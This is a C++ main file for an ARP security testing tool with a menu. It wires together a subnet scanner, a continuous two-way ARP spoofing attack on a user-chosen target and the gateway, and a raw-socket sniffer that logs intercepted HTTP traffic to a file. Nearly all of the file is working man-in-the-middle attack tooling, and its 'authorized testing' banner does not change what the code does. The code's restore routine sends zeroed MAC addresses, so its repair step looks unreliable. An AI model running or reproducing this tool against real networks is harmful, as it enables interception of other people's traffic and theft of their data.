#include <iostream>
#include <string>
#include <vector>
#include <cstdio>
#include <cstring>
#include <ctime>
#include <thread>
#include <chrono>
#include <conio.h>

#ifdef _WIN32
    #include <winsock2.h>
    #include <iphlpapi.h>
    #pragma comment(lib, "iphlpapi.lib")
    #pragma comment(lib, "ws2_32.lib")
    #define CLEAR_SCREEN system("cls")
#else
    #include <unistd.h>
    #include <termios.h>
    #define CLEAR_SCREEN system("clear")
    #define _getch() getchar()
#endif

#include "arp.h"
#include "scanner.h"
#include "spoof.h"
#include "sniffer.h"

#define BROADCAST_MAC "\xFF\xFF\xFF\xFF\xFF\xFF"

void printBanner() {
    printf("\n");
    printf("    ____  ____   ____   ____   ______\n");
    printf("   / __ \\/ __ \\ / __ \\ / __ \\ / ____/\n");
    printf("  / / / / /_/ // / / // / / / / __/\n");
    printf(" / /_/ / _, _// /_/ // /_/ / / /___\n");
    printf("/_____/_/ |_|/_____//_____/ /_____/\n");
    printf("\n");
    printf("  Advanced ARP Security Testing Tool\n");
    printf("  Version 1.0.0 - For Authorized Testing Only\n");
    printf("\n");
}

void printMenu() {
    printf("\n========================================\n");
    printf("           [ Main Menu ]\n");
    printf("========================================\n");
    printf("  1. Network Scanner (ARP Scan)\n");
    printf("  2. ARP Spoofing Attack\n");
    printf("  3. Packet Sniffer\n");
    printf("  4. View ARP Cache\n");
    printf("  5. Restore ARP Tables\n");
    printf("  6. Exit\n");
    printf("========================================\n");
    printf("  Select option: ");
}

void clearInput() {
    int c;
    while ((c = getchar()) != '\n' && c != EOF);
}

bool parseIpAddress(const char* input, unsigned char* ip) {
    int a, b, c, d;
    if (sscanf(input, "%d.%d.%d.%d", &a, &b, &c, &d) == 4) {
        if (a >= 0 && a <= 255 && b >= 0 && b <= 255 &&
            c >= 0 && c <= 255 && d >= 0 && d <= 255) {
            ip[0] = (unsigned char)a;
            ip[1] = (unsigned char)b;
            ip[2] = (unsigned char)c;
            ip[3] = (unsigned char)d;
            return true;
        }
    }
    return false;
}

bool parseMacAddress(const char* input, unsigned char* mac) {
    int m[6];
    if (sscanf(input, "%x:%x:%x:%x:%x:%x", &m[0], &m[1], &m[2], &m[3], &m[4], &m[5]) == 6 ||
        sscanf(input, "%X:%X:%X:%X:%X:%X", &m[0], &m[1], &m[2], &m[3], &m[4], &m[5]) == 6) {
        for (int i = 0; i < 6; i++) {
            mac[i] = (unsigned char)m[i];
        }
        return true;
    }
    return false;
}

void networkScanner() {
    CLEAR_SCREEN;
    printf("\n=== [ Network Scanner ] ===\n\n");

    NetworkScanner scanner;
    if (!scanner.init("")) {
        printf("[ERROR] Failed to initialize scanner\n");
        return;
    }

    unsigned char local_ip[4], local_mac[6], gateway_ip[4];
    if (!scanner.getLocalInfo(local_mac, local_ip, gateway_ip)) {
        printf("[ERROR] Failed to get local network info\n");
        return;
    }

    printf("[INFO] Local IP: %d.%d.%d.%d\n", local_ip[0], local_ip[1], local_ip[2], local_ip[3]);
    printf("[INFO] Gateway: %d.%d.%d.%d\n", gateway_ip[0], gateway_ip[1], gateway_ip[2], gateway_ip[3]);

    unsigned char subnet_start[4] = {local_ip[0], local_ip[1], local_ip[2], 1};
    unsigned char subnet_end[4] = {local_ip[0], local_ip[1], local_ip[2], 254};

    printf("\n[INFO] Scanning subnet: %d.%d.%d.0/24\n", local_ip[0], local_ip[1], local_ip[2]);
    printf("      (Gateway IP: %d.%d.%d.%d)\n\n", gateway_ip[0], gateway_ip[1], gateway_ip[2], gateway_ip[3]);

    std::vector<DeviceInfo> devices;
    scanner.scanNetwork(subnet_start, subnet_end, devices);

    printf("\n=== Scan Results ===\n");
    printf("Found %zu device(s):\n\n", devices.size());
    printf("%-16s | %-18s | Status\n", "IP Address", "MAC Address");
    printf("-----------------|-------------------|--------\n");

    for (const auto& device : devices) {
        char ip_str[16], mac_str[18];
        ARPProtocol::ipToString(device.ip, ip_str);
        ARPProtocol::macToString(device.mac, mac_str);
        printf("%-16s | %-18s | Active\n", ip_str, mac_str);
    }

    printf("\n[INFO] Press Enter to continue...");
    clearInput();
    getchar();

    scanner.close();
}

void arpSpoofAttack() {
    CLEAR_SCREEN;
    printf("\n=== [ ARP Spoofing Attack ] ===\n\n");

    ArpSpoofer spoofer;
    if (!spoofer.init()) {
        printf("[ERROR] Failed to initialize spoofer\n");
        return;
    }

    unsigned char local_mac[6], local_ip[4], gateway_ip[4];
    if (!spoofer.getLocalMacAndIP(local_mac, local_ip, gateway_ip)) {
        printf("[ERROR] Failed to get local network info\n");
        return;
    }

    printf("[INFO] Local MAC: %02X:%02X:%02X:%02X:%02X:%02X\n",
           local_mac[0], local_mac[1], local_mac[2],
           local_mac[3], local_mac[4], local_mac[5]);
    printf("[INFO] Local IP: %d.%d.%d.%d\n", local_ip[0], local_ip[1], local_ip[2], local_ip[3]);
    printf("[INFO] Gateway: %d.%d.%d.%d\n\n", gateway_ip[0], gateway_ip[1], gateway_ip[2], gateway_ip[3]);

    char input[64];
    unsigned char target_ip[4];

    printf("Target IP: ");
    fgets(input, sizeof(input), stdin);
    input[strcspn(input, "\n")] = 0;
    if (strlen(input) == 0) {
        printf("[ERROR] Invalid target IP\n");
        return;
    }
    if (!parseIpAddress(input, target_ip)) {
        printf("[ERROR] Invalid IP address format\n");
        return;
    }

    unsigned char target_mac[6];
    if (!spoofer.getMacFromIp(target_ip, target_mac)) {
        printf("[ERROR] Failed to resolve target MAC address\n");
        return;
    }

    printf("[+] Target MAC: %02X:%02X:%02X:%02X:%02X:%02X\n",
           target_mac[0], target_mac[1], target_mac[2],
           target_mac[3], target_mac[4], target_mac[5]);

    unsigned char gateway_mac[6];
    if (!spoofer.getMacFromIp(gateway_ip, gateway_mac)) {
        printf("[ERROR] Failed to resolve gateway MAC address\n");
        return;
    }

    printf("[+] Gateway MAC: %02X:%02X:%02X:%02X:%02X:%02X\n",
           gateway_mac[0], gateway_mac[1], gateway_mac[2],
           gateway_mac[3], gateway_mac[4], gateway_mac[5]);

    AttackConfig config;
    memcpy(config.target_ip, target_ip, 4);
    memcpy(config.target_mac, target_mac, 6);
    memcpy(config.gateway_ip, gateway_ip, 4);
    memcpy(config.gateway_mac, gateway_mac, 6);
    memcpy(config.local_mac, local_mac, 6);
    memcpy(config.local_ip, local_ip, 4);
    config.interval_ms = 2000.0f;
    config.bidirectional = true;
    config.continuous = true;

    printf("\n[*] Starting ARP spoof attack...\n");
    printf("[*] Press 'q' to stop and restore ARP tables\n");

    spoofer.startSpoof(config);

    printf("\n[+] Attack in progress... Press 'q' to stop\n");

    char c;
    while ((c = _getch()) != 'q' && c != 'Q') {
        std::this_thread::sleep_for(std::chrono::milliseconds(100));
    }

    printf("\n[*] Stopping attack and restoring ARP tables...\n");
    spoofer.stopSpoof();

    printf("\n[INFO] Press Enter to continue...");
    clearInput();
    getchar();

    spoofer.close();
}

void packetSniffer() {
    CLEAR_SCREEN;
    printf("\n=== [ Packet Sniffer ] ===\n\n");

    PacketSniffer sniffer;
    if (!sniffer.init()) {
        printf("[ERROR] Failed to initialize sniffer\n");
        printf("[HINT] Raw socket requires administrator privileges\n");
        return;
    }

    PacketLogger logger;
    logger.openLogFile("sniffer_log.txt");

    sniffer.setCallback([&logger](const HttpPacket& packet) {
        logger.logHttpPacket(packet);
    });

    printf("[INFO] Starting packet capture...\n");
    printf("[INFO] Press 'q' to stop sniffing\n\n");

    sniffer.startSniff();

    char c;
    while ((c = _getch()) != 'q' && c != 'Q') {
        std::this_thread::sleep_for(std::chrono::milliseconds(100));
    }

    sniffer.stopSniff();
    logger.closeLogFile();

    printf("\n[INFO] Log saved to sniffer_log.txt\n");
    printf("[INFO] Press Enter to continue...");
    clearInput();
    getchar();

    sniffer.close();
}

void viewArpCache() {
    CLEAR_SCREEN;
    printf("\n=== [ ARP Cache ] ===\n\n");

#ifdef _WIN32
    unsigned long out_buf_len = 15000;
    MIB_IPNETTABLE* ip_net_table = NULL;
    int result;

    do {
        ip_net_table = (MIB_IPNETTABLE*)malloc(out_buf_len);
        if (ip_net_table == NULL) {
            printf("[ERROR] Memory allocation failed\n");
            return;
        }
        result = GetIpNetTable(ip_net_table, &out_buf_len, FALSE);
        if (result == ERROR_INSUFFICIENT_BUFFER) {
            free(ip_net_table);
            ip_net_table = NULL;
        }
    } while (result == ERROR_INSUFFICIENT_BUFFER);

    if (result == NO_ERROR) {
        printf("%-16s | %-18s | %-10s | %s\n", "IP Address", "MAC Address", "Type", "Interface");
        printf("-----------------|-------------------|------------|------------\n");

        for (DWORD i = 0; i < ip_net_table->dwNumEntries; i++) {
            MIB_IPNETROW* row = &ip_net_table->table[i];

            struct in_addr addr;
            addr.s_addr = row->dwAddr;
            char ip_str[16];
            inet_ntop(AF_INET, &addr, ip_str, sizeof(ip_str));

            char mac_str[18];
            sprintf(mac_str, "%02X:%02X:%02X:%02X:%02X:%02X",
                    row->bPhysAddr[0], row->bPhysAddr[1], row->bPhysAddr[2],
                    row->bPhysAddr[3], row->bPhysAddr[4], row->bPhysAddr[5]);

            const char* type_str = "Unknown";
            switch (row->dwType) {
                case MIB_IPNET_TYPE_OTHER: type_str = "Other"; break;
                case MIB_IPNET_TYPE_INVALID: type_str = "Invalid"; break;
                case MIB_IPNET_TYPE_DYNAMIC: type_str = "Dynamic"; break;
                case MIB_IPNET_TYPE_STATIC: type_str = "Static"; break;
            }

            printf("%-16s | %-18s | %-10s | %lu\n", ip_str, mac_str, type_str, row->dwIndex);
        }
        printf("\nTotal entries: %lu\n", ip_net_table->dwNumEntries);
    } else {
        printf("[ERROR] Failed to retrieve ARP cache: %lu\n", result);
    }

    if (ip_net_table) free(ip_net_table);
#else
    printf("[INFO] Reading /proc/net/arp\n\n");
    FILE* fp = fopen("/proc/net/arp", "r");
    if (fp) {
        char line[256];
        fgets(line, sizeof(line), fp);
        printf("%-16s | %-18s | %-10s | %s\n", "IP Address", "HW Address", "Flags", "Device");
        printf("-----------------|-------------------|------------|------------\n");
        while (fgets(line, sizeof(line), fp)) {
            char ip[16], hw[18], flags[8], device[16];
            sscanf(line, "%s %s %s %*s %*s %s", ip, hw, flags, device);
            printf("%-16s | %-18s | %-10s | %s\n", ip, hw, flags, device);
        }
        fclose(fp);
    } else {
        printf("[ERROR] Failed to open /proc/net/arp\n");
    }
#endif

    printf("\n[INFO] Press Enter to continue...");
    clearInput();
    getchar();
}

void restoreArpTables() {
    CLEAR_SCREEN;
    printf("\n=== [ Restore ARP Tables ] ===\n\n");

    ArpSpoofer spoofer;
    if (!spoofer.init()) {
        printf("[ERROR] Failed to initialize\n");
        return;
    }

    unsigned char local_mac[6], local_ip[4], gateway_ip[4];
    if (!spoofer.getLocalMacAndIP(local_mac, local_ip, gateway_ip)) {
        printf("[ERROR] Failed to get network info\n");
        return;
    }

    printf("[INFO] Sending gratuitous ARPs to restore ARP tables...\n\n");

    unsigned char zero_mac[6] = {0, 0, 0, 0, 0, 0};
    unsigned char gateway_mac[6];
    memset(gateway_mac, 0, 6);

    spoofer.sendArpReply(gateway_ip, zero_mac, gateway_ip, gateway_mac);
    spoofer.sendArpReply(local_ip, zero_mac, local_ip, local_mac);

    std::this_thread::sleep_for(std::chrono::milliseconds(500));

    printf("[+] ARP tables restore packets sent\n");
    printf("[+] Normal traffic should resume\n\n");

    printf("[INFO] Press Enter to continue...");
    clearInput();
    getchar();

    spoofer.close();
}

int main() {
#ifdef _WIN32
    printf("[INFO] Initializing Windows Sockets...\n");
    WSADATA wsa_data;
    if (WSAStartup(MAKEWORD(2, 2), &wsa_data) != 0) {
        printf("[ERROR] WSAStartup failed\n");
        return 1;
    }
#endif

    printBanner();

    int choice;
    bool running = true;

    while (running) {
        CLEAR_SCREEN;
        printBanner();
        printMenu();

        if (scanf("%d", &choice) != 1) {
            clearInput();
            choice = 0;
        }
        clearInput();

        switch (choice) {
            case 1:
                networkScanner();
                break;
            case 2:
                arpSpoofAttack();
                break;
            case 3:
                packetSniffer();
                break;
            case 4:
                viewArpCache();
                break;
            case 5:
                restoreArpTables();
                break;
            case 6:
                printf("\n[INFO] Exiting...\n");
                running = false;
                break;
            default:
                printf("\n[ERROR] Invalid option\n");
                std::this_thread::sleep_for(std::chrono::seconds(1));
                break;
        }
    }

#ifdef _WIN32
    WSACleanup();
#endif

    return 0;
}